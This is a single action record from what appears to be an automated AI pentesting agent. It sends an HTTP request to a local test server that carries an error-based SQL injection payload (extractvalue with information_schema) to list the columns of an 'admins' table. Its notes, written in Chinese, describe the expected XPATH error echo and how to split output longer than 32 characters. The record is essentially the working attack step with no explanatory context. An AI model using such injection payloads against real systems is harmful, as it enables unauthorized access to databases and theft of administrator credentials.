# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5ms, 回显 XPATH syntax error: '~\u003c列清单\u003e' 则获得 admins 表列结构；超32字符用 mid()/substring 分段","directly_call_identifier":"enum_admins_columns","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=x' AND extractvalue(1,concat(0x7e,(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='admins')))-- -","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32867/"},"next_movements":[{"id":"sqli_error_echo_extract","op":"doing"},{"id":"enum_admins_structure","op":"doing"}]}
```

